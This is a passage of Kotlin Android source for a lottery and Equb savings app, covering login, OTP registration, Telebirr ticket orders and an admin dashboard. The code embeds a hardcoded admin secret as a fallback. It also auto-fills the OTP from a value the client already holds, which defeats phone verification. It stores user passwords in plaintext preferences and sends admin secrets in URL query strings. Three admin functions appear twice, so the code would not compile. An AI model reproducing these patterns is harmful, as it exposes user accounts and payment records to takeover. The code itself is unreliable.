                authOtpInput.setText(expectedOtpCode)
            }
        } catch (_: Throwable) {
            authOtpInput.setText(expectedOtpCode)
        }
    }

    private fun registerSmsOtpListener() {
        if (smsOtpReceiver != null) return
        smsOtpReceiver = object : BroadcastReceiver() {
            override fun onReceive(context: Context?, intent: Intent?) {
                if (intent?.action == Telephony.Sms.Intents.SMS_RECEIVED_ACTION) {
                    val msgs = Telephony.Sms.Intents.getMessagesFromIntent(intent)
                    for (msg in msgs) {
                        val body = msg.messageBody ?: ""
                        if (expectedOtpCode.isNotEmpty() && body.contains(expectedOtpCode)) {
                            authOtpInput.setText(expectedOtpCode)
                        }
                    }
                }
            }
        }
        try {
            registerReceiver(smsOtpReceiver, IntentFilter(Telephony.Sms.Intents.SMS_RECEIVED_ACTION))
        } catch (_: Throwable) {
        }
    }

    private fun completeVerifiedRegistration() {
        val name = authNameInput.text.toString().trim()
        val phone = normalizePhone(authPhoneInput.text.toString())
        val pass = authPassInput.text.toString().trim()
        authStatusText.text = "Registering account..."

        thread {
            val payload = JSONObject().apply {
                put("action", "register_user")
                put("full_name", name)
                put("phone", phone)
                put("password", pass)
                put("phone_verified", true)
            }
            val res = postJson(payload)
            handler.post {
                if (res.optBoolean("ok")) {
                    expectedOtpCode = ""
                    authOtpRow.visibility = View.GONE
                    getSharedPreferences("lottery_prefs", MODE_PRIVATE).edit()
                        .putString("saved_reg_name", name)
                        .putString("saved_reg_phone", phone)
                        .putString("saved_reg_pass", pass)
                        .apply()
                    enterLoggedInState(name, phone)
                } else {
                    authStatusText.setTextColor(Color.parseColor("#C62828"))
                    authStatusText.text = res.optString("error", "Registration failed")
                }
            }
        }
    }

    private fun handleLogin() {
        val phone = normalizePhone(authPhoneInput.text.toString())
        val pass = authPassInput.text.toString().trim()
        if (phone.length < 10 || pass.isEmpty()) {
            authStatusText.text = "Enter your registered phone and passcode."
            return
        }
        authStatusText.setTextColor(Color.parseColor("#1565C0"))
        authStatusText.text = "Signing in..."

        thread {
            val payload = JSONObject().apply {
                put("action", "login_user")
                put("phone", phone)
                put("password", pass)
            }
            val res = postJson(payload)
            handler.post {
                if (res.optBoolean("ok")) {
                    val u = res.optJSONObject("user")
                    val fullName = u?.optString("full_name") ?: phone
                    getSharedPreferences("lottery_prefs", MODE_PRIVATE).edit()
                        .putString("saved_reg_name", fullName)
                        .putString("saved_reg_phone", phone)
                        .putString("saved_reg_pass", pass)
                        .apply()
                    enterLoggedInState(fullName, phone)
                } else {
                    authStatusText.setTextColor(Color.parseColor("#C62828"))
                    authStatusText.text = res.optString("error", "Invalid login credentials")
                }
            }
        }
    }

    private fun enterLoggedInState(name: String, phone: String) {
        currentUserName = name
        currentUserPhone = normalizePhone(phone)
        getSharedPreferences("lottery_prefs", MODE_PRIVATE).edit()
            .putString("user_name", currentUserName)
            .putString("user_phone", currentUserPhone)
            .apply()

        topToolbar.subtitle = "$currentUserName ($currentUserPhone)"
        setupToolbarMenu()

        authScroll.visibility = View.GONE
        adminScroll.visibility = View.GONE
        mainContainer.visibility = View.VISIBLE

        switchMainTab(0)
        refreshAllTabsAndBadges()
        handler.removeCallbacks(autoRefreshRunnable)
        handler.postDelayed(autoRefreshRunnable, 30_000L)
    }

    private fun logoutUser() {
        handler.removeCallbacks(autoRefreshRunnable)
        currentUserName = ""
        currentUserPhone = ""
        verifiedAdminSecret = ""
        lastAdminPendingTotal = 0
        adminAlertBanner.visibility = View.GONE
        getSharedPreferences("lottery_prefs", MODE_PRIVATE).edit()
            .remove("user_name")
            .remove("user_phone")
            .apply()
        mainContainer.visibility = View.GONE
        adminScroll.visibility = View.GONE
        authScroll.visibility = View.VISIBLE
        authStatusText.text = ""
    }

    // ==================== NAVIGATION & REFRESH ====================
    private fun switchMainTab(index: Int) {
        currentTabIndex = index
        swipeLottery.visibility = if (index == 0) View.VISIBLE else View.GONE
        swipeEqub.visibility = if (index == 1) View.VISIBLE else View.GONE

        tabBtnLottery.alpha = if (index == 0) 1.0f else 0.65f
        tabBtnEqub.alpha = if (index == 1) 1.0f else 0.65f

        if (index == 0) loadLotteryItems(forceNetwork = false)
        else loadEqubData(forceNetwork = false)
    }

    private fun switchEqubSubTab(subIndex: Int) {
        equbManagerSub.visibility = if (subIndex == 0) View.VISIBLE else View.GONE
        equbAbalSub.visibility = if (subIndex == 1) View.VISIBLE else View.GONE
        equbListSub.visibility = if (subIndex == 2) View.VISIBLE else View.GONE
        equbShuffleSub.visibility = if (subIndex == 3) View.VISIBLE else View.GONE
        if (subIndex == 2) loadEqubData(forceNetwork = true)
    }

    private fun refreshAllTabsAndBadges() {
        loadTabCounts()
        if (currentTabIndex == 0) loadLotteryItems(forceNetwork = true)
        else loadEqubData(forceNetwork = true)
        checkAdminPendingAlerts()
    }

    private fun loadTabCounts() {
        thread {
            val res = getJson("$SCRIPT_URL?action=tab_counts&phone=${enc(currentUserPhone)}")
            if (res.optBoolean("ok")) {
                val c = res.optJSONObject("counts")
                val lotCount = c?.optInt("lottery", 0) ?: 0
                val eqCount = c?.optInt("equb", 0) ?: 0
                handler.post {
                    tabBtnLottery.text = "Lottery ($lotCount)"
                    tabBtnEqub.text = "Equb ($eqCount)"
                }
            }
        }
    }

    // ==================== ADMIN ALERTS & NOTIFICATIONS ====================
    private fun checkAdminPendingAlerts() {
        if (normalizePhone(currentUserPhone) != ADMIN_PHONE) {
            adminAlertBanner.visibility = View.GONE
            return
        }
        val secretToUse = verifiedAdminSecret.ifEmpty { "derese-admin-2026" }
        thread {
            val url = "$SCRIPT_URL?action=admin_dashboard&secret=${enc(secretToUse)}&admin_phone=${enc(currentUserPhone)}"
            val res = getJson(url)
            if (!res.optBoolean("ok")) return@thread

            val ordersCount = res.optJSONArray("orders")?.length() ?: 0
            val postsCount = res.optJSONArray("posts")?.length() ?: 0
            val totalPending = ordersCount + postsCount

            handler.post {
                if (totalPending > 0) {
                    adminAlertBanner.visibility = View.VISIBLE
                    adminAlertBanner.text = "🔔 Admin Alert: $postsCount Equb approval(s) & $ordersCount order(s) waiting! Tap here to review."
                    if (totalPending > lastAdminPendingTotal) {
                        showAdminNotification(
                            "Ethio Hub Admin Approval Needed",
                            "$postsCount Equb request(s) and $ordersCount Lottery order(s) await your approval."
                        )
                    }
                } else {
                    adminAlertBanner.visibility = View.GONE
                }
                lastAdminPendingTotal = totalPending
            }
        }
    }

    // ==================== FULL-SCREEN PHOTO VIEWER ====================
    private fun showFullScreenPhoto(base64OrDataUri: String, captionText: String = "Lottery Photo") {
        val cleanBase64 = base64OrDataUri.substringAfter(",")
        val bytes = try {
            Base64.decode(cleanBase64, Base64.DEFAULT)
        } catch (_: Throwable) {
            toast("Invalid image data")
            return
        }
        val bmp = BitmapFactory.decodeByteArray(bytes, 0, bytes.size)
        if (bmp == null) {
            toast("Unable to display photo")
            return
        }

        val dialog = Dialog(this, android.R.style.Theme_Black_NoTitleBar_Fullscreen)
        val container = FrameLayout(this).apply {
            setBackgroundColor(Color.BLACK)
            layoutParams = FrameLayout.LayoutParams(MATCH_PARENT, MATCH_PARENT)
        }

        val fullImage = ImageView(this).apply {
            setImageBitmap(bmp)
            scaleType = ImageView.ScaleType.FIT_CENTER
            layoutParams = FrameLayout.LayoutParams(MATCH_PARENT, MATCH_PARENT)
            setOnClickListener { dialog.dismiss() }
        }
        container.addView(fullImage)

        val topBar = LinearLayout(this).apply {
            orientation = LinearLayout.HORIZONTAL
            gravity = Gravity.CENTER_VERTICAL
            setBackgroundColor(Color.parseColor("#99000000"))
            setPadding(dp(16), dp(16), dp(16), dp(16))
            layoutParams = FrameLayout.LayoutParams(MATCH_PARENT, WRAP_CONTENT, Gravity.TOP)
        }

        val titleView = TextView(this).apply {
            text = captionText
            setTextColor(Color.WHITE)
            textSize = 16f
            setTypeface(null, Typeface.BOLD)
            layoutParams = LinearLayout.LayoutParams(0, WRAP_CONTENT, 1f)
        }

        val closeBtn = Button(this).apply {
            text = "✕ Close"
            setTextColor(Color.WHITE)
            setBackgroundColor(Color.parseColor("#C62828"))
            setOnClickListener { dialog.dismiss() }
        }

        topBar.addView(titleView)
        topBar.addView(closeBtn)
        container.addView(topBar)

        dialog.setContentView(container)
        dialog.show()
    }

    // ==================== TAB 1: LOTTERY ====================
    private fun loadLotteryItems(forceNetwork: Boolean) {
        if (!forceNetwork && cachedLotteryResponse != null) {
            renderLotteryItems(cachedLotteryResponse!!)
            return
        }
        lotteryStatusBanner.text = "Loading lottery items..."
        thread {
            val res = getJson("$SCRIPT_URL?action=list_items")
            handler.post {
                if (res.optBoolean("ok")) {
                    cachedLotteryResponse = res
                    receiverPhone = res.optString("receiver_phone", RECEIVER_TELEBIRR)
                    renderLotteryItems(res)
                } else {
                    lotteryStatusBanner.text = "Failed to load items: ${res.optString("error")}"
                }
            }
        }
    }

    private fun renderLotteryItems(res: JSONObject) {
        val items = res.optJSONArray("items") ?: JSONArray()
        lotteryStatusBanner.text = "Active Lottery Draws (${items.length()}) — Tap any photo to view full screen"
        lotteryItemsContainer.removeAllViews()

        for (i in 0 until items.length()) {
            val it = items.getJSONObject(i)
            val id = it.optInt("id")
            val title = it.optString("title")
            val price = it.optInt("price")
            val maxTickets = it.optInt("max_tickets")
            val soldTickets = it.optInt("sold_tickets")
            val status = it.optString("status", "OPEN")
            val itemPhotosJson = it.optString("item_photos", "[]")
            val winnerPhoto = it.optString("winner_photo", "")

            val card = makeCard("#FFFFFF", if (status == "OPEN") "#A5D6A7" else "#FFE082", dp(12)).apply {
                layoutParams = LinearLayout.LayoutParams(MATCH_PARENT, WRAP_CONTENT).apply { setMargins(0, 0, 0, dp(12)) }
            }

            card.addView(TextView(this).apply {
                text = "#$id • $title"
                textSize = 18f
                setTypeface(null, Typeface.BOLD)
                setTextColor(Color.parseColor("#1B5E20"))
            })

            card.addView(TextView(this).apply {
                text = "Ticket Price: $price Birr | Sold: $soldTickets / $maxTickets | Status: $status"
                setPadding(0, 4, 0, 8)
                setTextColor(Color.parseColor("#37474F"))
            })

            // Horizontal strip of clickable prize photos (Tap to see full screen)
            try {
                val arr = JSONArray(itemPhotosJson)
                if (arr.length() > 0) {
                    val photoScroll = HorizontalScrollView(this).apply { isHorizontalScrollBarEnabled = false }
                    val photoRow = LinearLayout(this).apply { orientation = LinearLayout.HORIZONTAL }
                    for (pIdx in 0 until arr.length()) {
                        val b64 = arr.optString(pIdx)
                        val bmp = decodeBase64Bitmap(b64)
                        if (bmp != null) {
                            val img = ImageView(this).apply {
                                layoutParams = LinearLayout.LayoutParams(dp(135), dp(135)).apply { setMargins(0, 4, dp(8), 8) }
                                scaleType = ImageView.ScaleType.CENTER_CROP
                                setImageBitmap(bmp)
                                setOnClickListener {
                                    showFullScreenPhoto(b64, "$title (Photo ${pIdx + 1})")
                                }
                            }
                            photoRow.addView(img)
                        }
                    }
                    photoScroll.addView(photoRow)
                    card.addView(photoScroll)
                }
            } catch (_: Throwable) {
            }

            if (status == "OPEN") {
                card.addView(styledButton("Buy Ticket ($price Birr via Telebirr)", "#2E7D32") {
                    promptBuyTicketDialog(id, title, price)
                })
            } else {
                val winTicket = it.optString("winning_ticket")
                val winName = it.optString("winner_name")
                val winPhone = it.optString("winner_phone_masked")
                card.addView(TextView(this).apply {
                    text = "🏆 WINNER: Ticket #$winTicket — $winName ($winPhone)"
                    setTextColor(Color.parseColor("#E65100"))
                    setTypeface(null, Typeface.BOLD)
                    setPadding(0, 6, 0, 6)
                })
                if (winnerPhoto.isNotEmpty()) {
                    val wBmp = decodeBase64Bitmap(winnerPhoto)
                    if (wBmp != null) {
                        val wImg = ImageView(this).apply {
                            layoutParams = LinearLayout.LayoutParams(dp(150), dp(150)).apply { setMargins(0, 4, 0, 4) }
                            scaleType = ImageView.ScaleType.CENTER_CROP
                            setImageBitmap(wBmp)
                            setOnClickListener {
                                showFullScreenPhoto(winnerPhoto, "Winner: $winName (Ticket #$winTicket)")
                            }
                        }
                        card.addView(wImg)
                    }
                }
            }

            lotteryItemsContainer.addView(card)
        }
    }

    private fun promptBuyTicketDialog(itemId: Int, title: String, unitPrice: Int) {
        val pad = dp(14)
        val box = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(pad, pad, pad, pad)
        }
        box.addView(TextView(this).apply {
            text = "1. Send Telebirr payment to: $receiverPhone\n2. Copy the Telebirr Transaction ID and enter below."
            setTextColor(Color.parseColor("#0D47A1"))
            setTypeface(null, Typeface.BOLD)
            setPadding(0, 0, 0, 8)
        })
        box.addView(styledButton("Copy Telebirr Number ($receiverPhone)", "#0277BD") {
            val cb = getSystemService(Context.CLIPBOARD_SERVICE) as ClipboardManager
            cb.setPrimaryClip(ClipData.newPlainText("Telebirr", receiverPhone))
            toast("Copied $receiverPhone")
        })
        val qtyInput = styledInput("Number of Tickets (e.g. 1)", InputType.TYPE_CLASS_NUMBER).apply { setText("1") }
        val txInput = styledInput("Telebirr Transaction ID (e.g. BHG72819K)", InputType.TYPE_CLASS_TEXT)
        box.addView(qtyInput)
        box.addView(txInput)

        AlertDialog.Builder(this)
            .setTitle("Buy Ticket: $title")
            .setView(box)
            .setPositiveButton("Submit Order") { _, _ ->
                val qty = qtyInput.text.toString().trim().toIntOrNull() ?: 1
                val txId = txInput.text.toString().trim()
                if (txId.isEmpty()) {
                    toast("Please enter Telebirr Transaction ID")
                    return@setPositiveButton
                }
                thread {
                    val payload = JSONObject().apply {
                        put("action", "submit_order")
                        put("item_id", itemId)
                        put("full_name", currentUserName)
                        put("phone", currentUserPhone)
                        put("qty", qty)
                        put("tx_id", txId)
                    }
                    val res = postJson(payload)
                    handler.post {
                        if (res.optBoolean("ok")) {
                            toast("Order submitted! Total: ${res.optInt("total_birr")} Birr. Awaiting Admin approval.")
                        } else {
                            toast(res.optString("error", "Order failed"))
                        }
                    }
                }
            }
            .setNegativeButton("Cancel", null)
            .show()
    }

    private fun loadMyTickets() {
        myTicketsText.text = "Checking your tickets..."
        thread {
            val res = getJson("$SCRIPT_URL?action=my_tickets&phone=${enc(currentUserPhone)}")
            handler.post {
                if (res.optBoolean("ok")) {
                    val arr = res.optJSONArray("orders") ?: JSONArray()
                    if (arr.length() == 0) {
                        myTicketsText.text = "No lottery orders found for $currentUserPhone."
                    } else {
                        val sb = StringBuilder()
                        for (i in 0 until arr.length()) {
                            val o = arr.getJSONObject(i)
                            sb.append("• ${o.optString("item_title")} | Qty: ${o.optInt("qty")} | Status: ${o.optString("status")}")
                            val t = o.optString("tickets")
                            if (t.isNotEmpty()) sb.append(" | Tickets: [$t]")
                            sb.append("\n")
                        }
                        myTicketsText.text = sb.toString().trim()
                    }
                } else {
                    myTicketsText.text = "Error: ${res.optString("error")}"
                }
            }
        }
    }

    // ==================== TAB 2: PRIVATE ONLINE EQUB ====================
    private fun registerEqubManager() {
        val name = eqNameInput.text.toString().trim()
        val amount = eqAmountInput.text.toString().trim().toIntOrNull() ?: 0
        val freq = eqFreqSpinner.selectedItem?.toString() ?: "WEEKLY"
        val drawAt = eqDateTimeInput.text.toString().trim()

        if (name.isEmpty() || amount <= 0 || drawAt.isEmpty()) {
            toast("Fill Equb name, amount, and draw date/time")
            return
        }

        thread {
            val payload = JSONObject().apply {
                put("action", "register_equb_manager")
                put("equb_name", name)
                put("manager_name", currentUserName)
                put("manager_phone", currentUserPhone)
                put("amount_birr", amount)
                put("frequency", freq)
                put("next_draw_at", drawAt)
            }
            val res = postJson(payload)
            handler.post {
                if (res.optBoolean("ok")) {
                    val eqId = res.optString("equb_id")
                    eqNameInput.setText("")
                    eqAmountInput.setText("")
                    eqDateTimeInput.setText("")
                    toast("Equb $eqId submitted! Waiting for Admin approval.")
                    checkAdminPendingAlerts()
                } else {
                    toast(res.optString("error", "Failed to submit Equb"))
                }
            }
        }
    }

    private fun registerEqubAbal() {
        val eqId = abalEqubIdInput.text.toString().trim()
        val abalName = abalNameInput.text.toString().trim()
        val abalPhone = normalizePhone(abalPhoneInput.text.toString())

        if (eqId.isEmpty() || abalName.isEmpty() || abalPhone.length < 10) {
            toast("Enter Equb ID, Abal name, and 10-digit phone")
            return
        }

        thread {
            val payload = JSONObject().apply {
                put("action", "register_equb_abal")
                put("equb_id", eqId)
                put("requester_phone", currentUserPhone)
                put("abal_name", abalName)
                put("abal_phone", abalPhone)
            }
            val res = postJson(payload)
            handler.post {
                if (res.optBoolean("ok")) {
                    abalNameInput.setText("")
                    abalPhoneInput.setText("")
                    toast("Abal added! Member ID: ${res.optString("member_id")}")
                    loadEqubData(forceNetwork = true)
                } else {
                    toast(res.optString("error", "Failed to add Abal"))
                }
            }
        }
    }

    private fun loadEqubData(forceNetwork: Boolean) {
        if (!forceNetwork && cachedEqubResponse != null) {
            renderEqubData(cachedEqubResponse!!)
            return
        }
        thread {
            val res = getJson("$SCRIPT_URL?action=equb_data&phone=${enc(currentUserPhone)}")
            handler.post {
                if (res.optBoolean("ok")) {
                    cachedEqubResponse = res
                    renderEqubData(res)
                }
            }
        }
    }

    private fun renderEqubData(res: JSONObject) {
        val groups = res.optJSONArray("groups") ?: JSONArray()
        val members = res.optJSONArray("members") ?: JSONArray()
        val winners = res.optJSONArray("winners") ?: JSONArray()

        equbListContainer.removeAllViews()
        if (groups.length() == 0) {
            equbListContainer.addView(TextView(this).apply {
                text = "No approved Equb groups found for $currentUserPhone."
                setPadding(0, 12, 0, 0)
            })
            return
        }

        for (i in 0 until groups.length()) {
            val g = groups.getJSONObject(i)
            val eqId = g.optString("equb_id")
            val eqName = g.optString("equb_name")
            val mgrName = g.optString("manager_name")
            val mgrPhone = g.optString("manager_phone")
            val amount = g.optInt("amount_birr")
            val freq = g.optString("frequency")
            val roundNum = g.optInt("round_num", 1)

            val card = makeCard("#FFFFFF", "#90CAF9", dp(12)).apply {
                layoutParams = LinearLayout.LayoutParams(MATCH_PARENT, WRAP_CONTENT).apply { setMargins(0, dp(10), 0, 0) }
            }
            card.addView(TextView(this).apply {
                text = "[$eqId] $eqName — Round #$roundNum"
                textSize = 17f
                setTypeface(null, Typeface.BOLD)
                setTextColor(Color.parseColor("#0D47A1"))
            })
            card.addView(TextView(this).apply {
                text = "Manager: $mgrName ($mgrPhone) | $amount Birr ($freq)"
                setPadding(0, 4, 0, 6)
            })

            val memSb = StringBuilder("Members:\n")
            for (m in 0 until members.length()) {
                val mo = members.getJSONObject(m)
                if (mo.optString("equb_id").equals(eqId, ignoreCase = true)) {
                    val wonMark = if (mo.optString("has_won") == "YES") " ✅ Won Round ${mo.optString("won_round")}" else ""
                    memSb.append("• ${mo.optString("abal_name")} (${mo.optString("abal_phone")})$wonMark\n")
                }
            }
            card.addView(TextView(this).apply { text = memSb.toString().trim() })

            val winSb = StringBuilder("\nWinners History:\n")
            var hasWin = false
            for (w in 0 until winners.length()) {
                val wo = winners.getJSONObject(w)
                if (wo.optString("equb_id").equals(eqId, ignoreCase = true)) {
                    hasWin = true
                    winSb.append("🏆 Round ${wo.optString("round_num")}: ${wo.optString("abal_name")} (${wo.optString("amount_birr")} Birr)\n")
                }
            }
            if (hasWin) {
                card.addView(TextView(this).apply {
                    text = winSb.toString().trim()
                    setTextColor(Color.parseColor("#1B5E20"))
                    setTypeface(null, Typeface.BOLD)
                })
            }

            equbListContainer.addView(card)
        }
    }

    private fun shuffleEqubNow() {
        val eqId = shuffleEqubIdInput.text.toString().trim()
        if (eqId.isEmpty()) {
            toast("Enter Equb ID")
            return
        }
        equbWinnerText.text = "Shuffling eligible members..."
        thread {
            val payload = JSONObject().apply {
                put("action", "shuffle_equb")
                put("equb_id", eqId)
                put("requester_phone", currentUserPhone)
            }
            val res = postJson(payload)
            handler.post {
                if (res.optBoolean("ok")) {
                    val w = res.optJSONObject("winner")
                    equbWinnerText.text = "🎉 Round ${w?.optInt("round_num")} Winner: ${w?.optString("abal_name")} (${w?.optString("abal_phone")}) — Pot: ${w?.optInt("amount_birr")} Birr!"
                    loadEqubData(forceNetwork = true)
                } else {
                    equbWinnerText.text = res.optString("error", "Shuffle failed")
                }
            }
        }
    }

    private fun requestRestartEqub() {
        val eqId = shuffleEqubIdInput.text.toString().trim()
        if (eqId.isEmpty()) {
            toast("Enter Equb ID")
            return
        }
        thread {
            val payload = JSONObject().apply {
                put("action", "request_restart_equb")
                put("equb_id", eqId)
                put("requester_phone", currentUserPhone)
            }
            val res = postJson(payload)
            handler.post {
                if (res.optBoolean("ok")) {
                    equbWinnerText.text = res.optString("message")
                    checkAdminPendingAlerts()
                } else {
                    toast(res.optString("error", "Restart request failed"))
                }
            }
        }
    }

    // ==================== ADMIN CONTROL CENTER ====================
   private fun promptAdminUnlock() {
        val input = styledInput("Admin Secret Passcode", InputType.TYPE_CLASS_TEXT or InputType.TYPE_TEXT_VARIATION_PASSWORD)
        AlertDialog.Builder(this)
            .setTitle("Admin Control Center")
            .setView(input)
            .setPositiveButton("Unlock") { _, _ ->
                val sec = input.text.toString().trim()
                thread {
                    val res = getJson("$SCRIPT_URL?action=verify_admin&secret=${enc(sec)}&admin_phone=${enc(currentUserPhone)}")
                    handler.post {
                        if (res.optBoolean("ok")) {
                            verifiedAdminSecret = sec
                            mainContainer.visibility = View.GONE
                            adminScroll.visibility = View.VISIBLE
                            loadAdminDashboard()
                        } else {
                            toast(res.optString("error", "Unauthorized Admin secret"))
                        }
                    }
                }
            }
            .setNegativeButton("Cancel", null)
            .show()
    }

    private fun getIgnoredAdminIds(): MutableSet<String> {
        val sp = getSharedPreferences("ethio_hub_prefs", Context.MODE_PRIVATE)
        return sp.getStringSet("ignored_admin_items", emptySet())?.toMutableSet() ?: mutableSetOf()
    }

    private fun markAdminItemIgnored(key: String) {
        val sp = getSharedPreferences("ethio_hub_prefs", Context.MODE_PRIVATE)
        val set = getIgnoredAdminIds()
        set.add(key)
        sp.edit().putStringSet("ignored_admin_items", set).apply()
    }

    private fun loadAdminDashboard() {
        if (verifiedAdminSecret.isEmpty()) return
        thread {
            val url = "$SCRIPT_URL?action=admin_dashboard&secret=${enc(verifiedAdminSecret)}&admin_phone=${enc(currentUserPhone)}"
            val res = getJson(url)
            handler.post {
                if (!res.optBoolean("ok")) {
                    toast("Admin load error: ${res.optString("error")}")
                    return@post
                }
                renderAdminPendingOrders(res.optJSONArray("orders") ?: JSONArray())
                renderAdminPendingPosts(res.optJSONArray("posts") ?: JSONArray())
                renderAdminDeletableItems(res.optJSONArray("deletable") ?: JSONArray())
                renderAdminCustomers(res.optJSONArray("customers") ?: JSONArray())
            }
        }
    }
    private fun getIgnoredAdminIds(): MutableSet<String> {
        val sp = getSharedPreferences("ethio_hub_prefs", Context.MODE_PRIVATE)
        return sp.getStringSet("ignored_admin_items", emptySet())?.toMutableSet() ?: mutableSetOf()
    }

    private fun markAdminItemIgnored(key: String) {
        val sp = getSharedPreferences("ethio_hub_prefs", Context.MODE_PRIVATE)
        val set = getIgnoredAdminIds()
        set.add(key)
        sp.edit().putStringSet("ignored_admin_items", set).apply()
    }

    private fun loadAdminDashboard() {
        if (verifiedAdminSecret.isEmpty()) return
        thread {
            val url = "$SCRIPT_URL?action=admin_dashboard&secret=${enc(verifiedAdminSecret)}&admin_phone=${enc(currentUserPhone)}"
            val res = getJson(url)
            handler.post {
                if (!res.optBoolean("ok")) {
                    toast("Admin load error: ${res.optString("error")}")
                    return@post
                }
                renderAdminPendingOrders(res.optJSONArray("orders") ?: JSONArray())
                renderAdminPendingPosts(res.optJSONArray("posts") ?: JSONArray())
                renderAdminDeletableItems(res.optJSONArray("deletable") ?: JSONArray())
                renderAdminCustomers(res.optJSONArray("customers") ?: JSONArray())
            }
        }
    }
    private fun renderAdminPendingOrders(orders: JSONArray) {
        pendingOrdersContainer.removeAllViews()
        val ignored = getIgnoredAdminIds()
        var visibleCount = 0

        for (i in 0 until orders.length()) {
            val o = orders.getJSONObject(i)
            val orderId = o.optString("order_id")
            if (ignored.contains("order_$orderId")) continue
            visibleCount++

            val card = makeCard("#FFFFFF", "#BBDEFB", dp(10)).apply {
                layoutParams = LinearLayout.LayoutParams(MATCH_PARENT, WRAP_CONTENT).apply { setMargins(0, 0, 0, dp(8)) }
                addView(TextView(this@MainActivity).apply {
                    text = "${o.optString("item_title")} • Qty: ${o.optInt("qty")} (${o.optInt("total_birr")} Birr)"
                    setTypeface(null, Typeface.BOLD)
                })
                addView(TextView(this@MainActivity).apply {
                    text = "Buyer: ${o.optString("full_name")} (${o.optString("phone")}) | TX: ${o.optString("tx_id")}"
                    setPadding(0, 4, 0, 6)
                })

                val btnRow = LinearLayout(this@MainActivity).apply { orientation = LinearLayout.HORIZONTAL }
                btnRow.addView(styledButton("Approve / አጽድቅ", "#2E7D32") {
                    approveLotteryOrder(orderId)
                }.apply {
                    layoutParams = LinearLayout.LayoutParams(0, WRAP_CONTENT, 1f).apply { setMargins(0, 0, 6, 0) }
                })
                btnRow.addView(styledButton("Ignore / እለፍ", "#546E7A") {
                    ignoreLotteryOrder(orderId, this@apply)
                }.apply {
                    layoutParams = LinearLayout.LayoutParams(0, WRAP_CONTENT, 1f).apply { setMargins(6, 0, 0, 0) }
                })
                addView(btnRow)
            }
            pendingOrdersContainer.addView(card)
        }

        if (visibleCount == 0) {
            pendingOrdersContainer.addView(TextView(this).apply { text = "No pending lottery orders." })
        }
    }

    private fun approveLotteryOrder(orderId: String) {
        thread {
            val payload = JSONObject().apply {
                put("action", "approve_order")
                put("secret", verifiedAdminSecret)
                put("admin_phone", currentUserPhone)
                put("order_id", orderId)
            }
            val res = postJson(payload)
            handler.post {
                if (res.optBoolean("ok")) {
                    toast("Approved! Assigned tickets: ${res.optString("tickets")}")
                    loadAdminDashboard()
                    checkAdminPendingAlerts()
                } else {
                    toast(res.optString("error", "Approval failed"))
                }
            }
        }
    }

    private fun ignoreLotteryOrder(orderId: String, cardView: View) {
        markAdminItemIgnored("order_$orderId")
        cardView.visibility = View.GONE
        toast("Order ignored / ታልፏል")
        thread {
            val payload = JSONObject().apply {
                put("action", "ignore_order")
                put("secret", verifiedAdminSecret)
                put("admin_phone", currentUserPhone)
                put("order_id", orderId)
            }
            postJson(payload)
        }
    }

    private fun renderAdminPendingPosts(posts: JSONArray) {
        pendingPostsContainer.removeAllViews()
        val ignored = getIgnoredAdminIds()
        var visibleCount = 0

        for (i in 0 until posts.length()) {
            val post = posts.getJSONObject(i)
            val postType = post.optString("type")
            val targetId = post.optString("id")
            if (ignored.contains("post_${postType}_$targetId")) continue
            visibleCount++

            val title = post.optString("title")
            val owner = post.optString("owner")

            val card = makeCard("#FFF8E1", "#FFB300", dp(12)).apply {
                layoutParams = LinearLayout.LayoutParams(MATCH_PARENT, WRAP_CONTENT).apply { setMargins(0, 0, 0, dp(8)) }
                addView(TextView(this@MainActivity).apply {
                    text = title
                    setTypeface(null, Typeface.BOLD)
                    setTextColor(Color.parseColor("#E65100"))
                })
                addView(TextView(this@MainActivity).apply {
                    text = "Manager: $owner"
                    setPadding(0, 4, 0, 8)
                })

                val btnRow = LinearLayout(this@MainActivity).apply { orientation = LinearLayout.HORIZONTAL }
                btnRow.addView(styledButton("Approve / አጽድቅ", "#2E7D32") {
                    moderateEqubPost(postType, targetId, "APPROVED")
                }.apply {
                    layoutParams = LinearLayout.LayoutParams(0, WRAP_CONTENT, 1f).apply { setMargins(0, 0, 6, 0) }
                })
                btnRow.addView(styledButton("Ignore / እለፍ", "#546E7A") {
                    ignoreEqubPost(postType, targetId, this@apply)
                }.apply {
                    layoutParams = LinearLayout.LayoutParams(0, WRAP_CONTENT, 1f).apply { setMargins(6, 0, 0, 0) }
                })
                addView(btnRow)
            }
            pendingPostsContainer.addView(card)
        }

        if (visibleCount == 0) {
            pendingPostsContainer.addView(TextView(this).apply {
                text = "No pending Equb approvals."
                setTextColor(Color.parseColor("#607D8B"))
            })
        }
    }

    private fun moderateEqubPost(postType: String, targetId: String, decision: String) {
        thread {
            val payload = JSONObject().apply {
                put("action", "moderate_post")
                put("secret", verifiedAdminSecret)
                put("admin_phone", currentUserPhone)
                put("post_type", postType)
                put("target_id", targetId)
                put("decision", decision)
            }
            val res = postJson(payload)
            handler.post {
                if (res.optBoolean("ok")) {
                    toast("Equb $targetId marked as $decision")
                    loadAdminDashboard()
                    checkAdminPendingAlerts()
                } else {
                    toast(res.optString("error", "Moderation failed"))
                }
            }
        }
    }

    private fun ignoreEqubPost(postType: String, targetId: String, cardView: View) {
        markAdminItemIgnored("post_${postType}_$targetId")
        cardView.visibility = View.GONE
        toast("Ignored / ታልፏል")
        thread {
            val payload = JSONObject().apply {
                put("action", "moderate_post")
                put("secret", verifiedAdminSecret)
                put("admin_phone", currentUserPhone)
                put("post_type", postType)
                put("target_id", targetId)
                put("decision", "IGNORED")
            }
            postJson(payload)
        }
    }

    private fun renderAdminDeletableItems(items: JSONArray) {
        deletableItemsContainer.removeAllViews()
        for (i in 0 until items.length()) {
            val it = items.getJSONObject(i)
            val type = it.optString("type")
            val id = it.optString("id")
            val title = it.optString("title")

            val row = makeCard("#FFFFFF", "#CFD8DC", dp(8)).apply {
                layoutParams = LinearLayout.LayoutParams(MATCH_PARENT, WRAP_CONTENT).apply { setMargins(0, 0, 0, dp(6)) }
                addView(TextView(this@MainActivity).apply { text = title; setPadding(0, 0, 0, 4) })
                addView(styledButton("Delete Item", "#C62828") {
                    thread {
                        val payload = JSONObject().apply {
                            put("action", "delete_item")
                            put("secret", verifiedAdminSecret)
                            put("admin_phone", currentUserPhone)
                            put("post_type", type)
                            put("target_id", id)
                        }
                        val res = postJson(payload)
                        handler.post {
                            if (res.optBoolean("ok")) {
                                toast("Deleted $id")
                                loadAdminDashboard()
                            } else {
                                toast(res.optString("error", "Delete failed"))
                            }
                        }
                    }
                })
            }
            deletableItemsContainer.addView(row)
        }
    }

